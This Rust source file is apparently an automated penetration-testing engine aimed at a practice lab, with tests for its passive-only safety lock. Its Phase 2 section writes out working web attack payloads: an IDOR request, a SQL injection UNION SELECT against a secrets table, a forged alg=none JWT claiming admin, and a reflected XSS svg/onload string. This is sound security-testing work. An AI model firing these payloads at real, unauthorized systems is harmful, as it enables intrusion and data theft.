//! 2-Phase Assessment Engine:
//! - Phase 1: Deterministic Tier-0 HTTP recon populates the Asset Graph (0 external tools required).
//! - Phase 2: Targeted multi-role & injection verification + JIT plugin suggestions + PoC Verifier Gate.

use std::collections::BTreeMap;
use std::time::{SystemTime, UNIX_EPOCH};

use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use penta_core::{Actor, AssetKind, AssetNode, EventBus, EventKind, FindingRecord, WorkspaceStore};
use penta_plugins::{PluginRegistry, run_tier0_http_probe};
use penta_policy::ScopePolicy;
use serde::{Deserialize, Serialize};
use serde_json::json;

use crate::vault::{AuthRole, CredentialVault};
use crate::verifier::{FindingStage, HttpPocSpec, verify_http_poc};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AssessmentReport {
    pub target_url: String,
    pub discovered_assets: usize,
    pub suggested_plugins: Vec<String>,
    pub verified_findings: Vec<FindingRecord>,
}

/// Run a deterministic 2-phase assessment against a scoped web target (e.g., `penta-lab`),
/// emitting Event Bus signals, JIT plugin suggestions, and PoC-verified findings.
///
/// When `policy.passive_only_lock()` is enabled, Phase 2 active exploitation probes are
/// skipped cleanly and only the passive Phase 1 recon report is returned.
pub async fn run_two_phase_assessment(
    base_url: &str,
    policy: &ScopePolicy,
    store: &WorkspaceStore,
    bus: &EventBus,
    vault: &CredentialVault,
    registry: Option<&PluginRegistry>,
    proxy_url: Option<&str>,
) -> Result<AssessmentReport, String> {
    let base = base_url.trim_end_matches('/');
    let mut suggested_plugins = Vec::new();
    let mut verified_findings = Vec::new();

    // Phase 1: Deterministic Tier-0 root probe (zero installed scanners needed)
    let probe = run_tier0_http_probe(policy, base, proxy_url)
        .await
        .map_err(|e| e.to_string())?;
    let origin_id = format!("origin:{base}");
    store
        .upsert_asset(
            &AssetNode {
                id: origin_id.clone(),
                kind: AssetKind::Origin,
                label: base.to_string(),
                metadata: json!({
                    "status": probe.status_code,
                    "title": probe.title,
                    "tech": probe.detected_tech,
                }),
            },
            now_ms(),
        )
        .map_err(|e| e.to_string())?;
    bus.publish_with_payload(
        Actor::Agent,
        EventKind::AssetDiscovered,
        format!(
            "Tier-0 probe discovered {base} (HTTP {})",
            probe.status_code
        ),
        json!({ "asset_id": origin_id, "status": probe.status_code }),
    );

    // Suggest zero-bloat plugins by capability if registry is loaded
    if let Some(reg) = registry {
        for cap in ["http-probe", "jwt-audit", "sqli-test"] {
            for hit in reg.suggest_by_capability(cap) {
                if !suggested_plugins.contains(&hit.id) {
                    suggested_plugins.push(hit.id.clone());
                    bus.publish_with_payload(
                        Actor::Agent,
                        EventKind::PluginSuggested,
                        format!("Suggested plugin '{}' for capability '{cap}'", hit.id),
                        json!({ "plugin_id": hit.id, "capability": cap, "tier": hit.tier }),
                    );
                }
            }
        }
    }

    // Respect NIST SP 800-82 passive-only safety lock: never fire Phase 2 exploit payloads.
    if !policy.passive_only_lock() {
        // Phase 2: Targeted verification checks (each requires passing the PoC Verifier Gate!)
        // 2a. Multi-role IDOR check (using UserA credential against UserB object #102)
        if let Ok((hdr_name, hdr_val)) = vault.header_for_role(AuthRole::UserA) {
            let mut headers = BTreeMap::new();
            headers.insert(hdr_name, hdr_val);
            let idor_poc = HttpPocSpec {
                method: "GET".to_string(),
                url: format!("{base}/api/invoices/102"),
                headers,
                body: None,
                expected_status: 200,
                expected_body_substring: "PENTA{idor_verified_102}".to_string(),
            };
            if let Ok(outcome) = verify_http_poc(policy, &idor_poc, proxy_url).await
                && FindingStage::Candidate.promote_if_replayed(outcome.passed)
                    == FindingStage::Verified
            {
                let ep_id = "endpoint:/api/invoices/102".to_string();
                let asset = AssetNode {
                    id: ep_id.clone(),
                    kind: AssetKind::Endpoint,
                    label: "GET /api/invoices/102".to_string(),
                    metadata: json!({ "vuln": "idor" }),
                };
                let finding = FindingRecord {
                    id: "F-001".to_string(),
                    title: "Broken Object Level Authorization (IDOR) on /api/invoices/{id}"
                        .to_string(),
                    severity: "high".to_string(),
                    vuln_class: "CWE-639".to_string(),
                    status: "verified".to_string(),
                    asset_id: Some(ep_id),
                    traffic_id: None,
                    summary:
                        "UserA token retrieved UserB invoice #102 without ownership authorization."
                            .to_string(),
                    poc_script: Some(outcome.curl_command),
                    created_at_ms: now_ms(),
                };
                record_verified_finding(
                    store,
                    bus,
                    &origin_id,
                    &asset,
                    finding,
                    &mut verified_findings,
                )?;
            }
        }

        // 2b. SQL Injection verification (No-Tool Fallback micro-probe using Tier-0 HTTP client)
        let sqli_poc = HttpPocSpec {
            method: "GET".to_string(),
            url: format!(
                "{base}/api/products/search?q=x%27%20UNION%20SELECT%20key_name,value%20FROM%20secrets--"
            ),
            headers: BTreeMap::new(),
            body: None,
            expected_status: 200,
            expected_body_substring: "PENTA{sqli_verified_db}".to_string(),
        };
        if let Ok(outcome) = verify_http_poc(policy, &sqli_poc, proxy_url).await
            && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
        {
            let ep_id = "endpoint:/api/products/search".to_string();
            let asset = AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /api/products/search".to_string(),
                metadata: json!({ "param": "q", "vuln": "sqli" }),
            };
            let finding = FindingRecord {
                id: "F-002".to_string(),
                title: "SQL Injection in /api/products/search?q=".to_string(),
                severity: "critical".to_string(),
                vuln_class: "CWE-89".to_string(),
                status: "verified".to_string(),
                asset_id: Some(ep_id),
                traffic_id: None,
                summary:
                    "Unsanitized `q` query parameter allows UNION SELECT extraction from hidden tables."
                        .to_string(),
                poc_script: Some(outcome.curl_command),
                created_at_ms: now_ms(),
            };
            record_verified_finding(
                store,
                bus,
                &origin_id,
                &asset,
                finding,
                &mut verified_findings,
            )?;
        }

        // 2c. JWT alg=none forgery verification
        let forged_hdr = URL_SAFE_NO_PAD.encode(r#"{"alg":"none","typ":"JWT"}"#);
        let forged_pay = URL_SAFE_NO_PAD.encode(r#"{"sub":"alice","role":"admin"}"#);
        let mut jwt_headers = BTreeMap::new();
        jwt_headers.insert(
            "Authorization".to_string(),
            format!("Bearer {forged_hdr}.{forged_pay}."),
        );
        let jwt_poc = HttpPocSpec {
            method: "GET".to_string(),
            url: format!("{base}/api/admin/flag"),
            headers: jwt_headers,
            body: None,
            expected_status: 200,
            expected_body_substring: "PENTA{jwt_alg_none_verified}".to_string(),
        };
        if let Ok(outcome) = verify_http_poc(policy, &jwt_poc, proxy_url).await
            && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
        {
            let ep_id = "endpoint:/api/admin/flag".to_string();
            let asset = AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /api/admin/flag".to_string(),
                metadata: json!({ "auth": "jwt", "vuln": "alg_none" }),
            };
            let finding = FindingRecord {
                id: "F-003".to_string(),
                title: "JWT Signature Bypass (alg=none) on /api/admin/flag".to_string(),
                severity: "critical".to_string(),
                vuln_class: "CWE-347".to_string(),
                status: "verified".to_string(),
                asset_id: Some(ep_id),
                traffic_id: None,
                summary:
                    "Endpoint accepts unsigned JWTs declaring `alg: none` and grants admin access."
                        .to_string(),
                poc_script: Some(outcome.curl_command),
                created_at_ms: now_ms(),
            };
            record_verified_finding(
                store,
                bus,
                &origin_id,
                &asset,
                finding,
                &mut verified_findings,
            )?;
        }

        // 2d. Reflected XSS verification
        let xss_poc = HttpPocSpec {
            method: "GET".to_string(),
            url: format!("{base}/search?q=%3Csvg/onload=alert(1)%3E"),
            headers: BTreeMap::new(),
            body: None,
            expected_status: 200,
            expected_body_substring: "<svg/onload=alert(1)>".to_string(),
        };
        if let Ok(outcome) = verify_http_poc(policy, &xss_poc, proxy_url).await
            && FindingStage::Candidate.promote_if_replayed(outcome.passed) == FindingStage::Verified
        {
            let ep_id = "endpoint:/search".to_string();
            let asset = AssetNode {
                id: ep_id.clone(),
                kind: AssetKind::Endpoint,
                label: "GET /search".to_string(),
                metadata: json!({ "param": "q", "vuln": "reflected_xss" }),
            };
            let finding = FindingRecord {
                id: "F-004".to_string(),
                title: "Reflected XSS in /search?q=".to_string(),
                severity: "medium".to_string(),
                vuln_class: "CWE-79".to_string(),
                status: "verified".to_string(),
                asset_id: Some(ep_id),
                traffic_id: None,
                summary:
                    "Query parameter `q` is echoed directly into HTML without output encoding."
                        .to_string(),
                poc_script: Some(outcome.curl_command),
                created_at_ms: now_ms(),
            };
            record_verified_finding(
                store,
                bus,
                &origin_id,
                &asset,
                finding,
                &mut verified_findings,
            )?;
        }
    }

    let discovered_assets = store
        .load_asset_graph()
        .map(|g| g.node_count())
        .map_err(|e| format!("failed to load asset graph: {e}"))?;

    Ok(AssessmentReport {
        target_url: base.to_string(),
        discovered_assets,
        suggested_plugins,
        verified_findings,
    })
}

fn record_verified_finding(
    store: &WorkspaceStore,
    bus: &EventBus,
    origin_id: &str,
    asset: &AssetNode,
    finding: FindingRecord,
    verified_findings: &mut Vec<FindingRecord>,
) -> Result<(), String> {
    store
        .upsert_asset(asset, now_ms())
        .map_err(|e| format!("failed to persist verified asset '{}': {e}", asset.id))?;
    store
        .add_asset_edge(origin_id, &asset.id, "exposes")
        .map_err(|e| {
            format!(
                "failed to persist asset edge '{}' -> '{}': {e}",
                origin_id, asset.id
            )
        })?;
    store
        .upsert_finding(&finding)
        .map_err(|e| format!("failed to persist verified finding '{}': {e}", finding.id))?;
    bus.publish(Actor::Agent, EventKind::FindingVerified, &finding.title);
    verified_findings.push(finding);
    Ok(())
}

fn now_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| i64::try_from(d.as_millis()).unwrap_or(0))
        .unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    #[tokio::test]
    async fn passive_only_lock_blocks_all_phase2_exploit_probes()
    -> Result<(), Box<dyn std::error::Error>> {
        let listener = TcpListener::bind("127.0.0.1:0").await?;
        let addr = listener.local_addr()?;
        let observed_paths: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let paths_clone = Arc::clone(&observed_paths);

        let server_handle = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                let mut buf = vec![0_u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                if let Some(first_line) = req.lines().next()
                    && let Some(path) = first_line.split_whitespace().nth(1)
                    && let Ok(mut guard) = paths_clone.lock()
                {
                    guard.push(path.to_string());
                }
                let body = "<html><title>Scoped Passive Target</title></html>";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            }
        });

        let policy =
            ScopePolicy::new(vec![addr.to_string()], vec![], true).with_passive_only_lock(true);
        let store = WorkspaceStore::open_in_memory()?;
        let bus = EventBus::new();
        let mut vault = CredentialVault::generate_ephemeral();
        vault.store_role_secret(
            "alice",
            AuthRole::UserA,
            "Authorization",
            "Bearer demo-token-alice",
        )?;

        let report = run_two_phase_assessment(
            &format!("http://{addr}"),
            &policy,
            &store,
            &bus,
            &vault,
            None,
            None,
        )
        .await
        .map_err(std::io::Error::other)?;

        server_handle.abort();

        assert_eq!(report.discovered_assets, 1);
        assert!(report.verified_findings.is_empty());
        assert!(store.list_findings()?.is_empty());

        let hit_paths = observed_paths.lock().map_err(|_| "mutex poisoned")?.clone();
        assert_eq!(hit_paths, vec!["/".to_string()]);
        Ok(())
    }

    #[tokio::test]
    async fn passive_only_lock_against_practice_lab_produces_zero_verified_findings()
    -> Result<(), Box<dyn std::error::Error>> {
        let lab = penta_lab::start_practice_lab(0).await?;
        let policy =
            ScopePolicy::new(vec![lab.addr.to_string()], vec![], true).with_passive_only_lock(true);
        let store = WorkspaceStore::open_in_memory()?;
        let bus = EventBus::new();
        let mut vault = CredentialVault::generate_ephemeral();
        vault.store_role_secret(
            "alice",
            AuthRole::UserA,
            "Authorization",
            "Bearer demo-token-alice",
        )?;

        let report =
            run_two_phase_assessment(&lab.base_url(), &policy, &store, &bus, &vault, None, None)
                .await
                .map_err(std::io::Error::other)?;

        assert_eq!(report.discovered_assets, 1);
        assert!(report.verified_findings.is_empty());
        assert!(store.list_findings()?.is_empty());
        lab.shutdown();
        Ok(())
    }
}
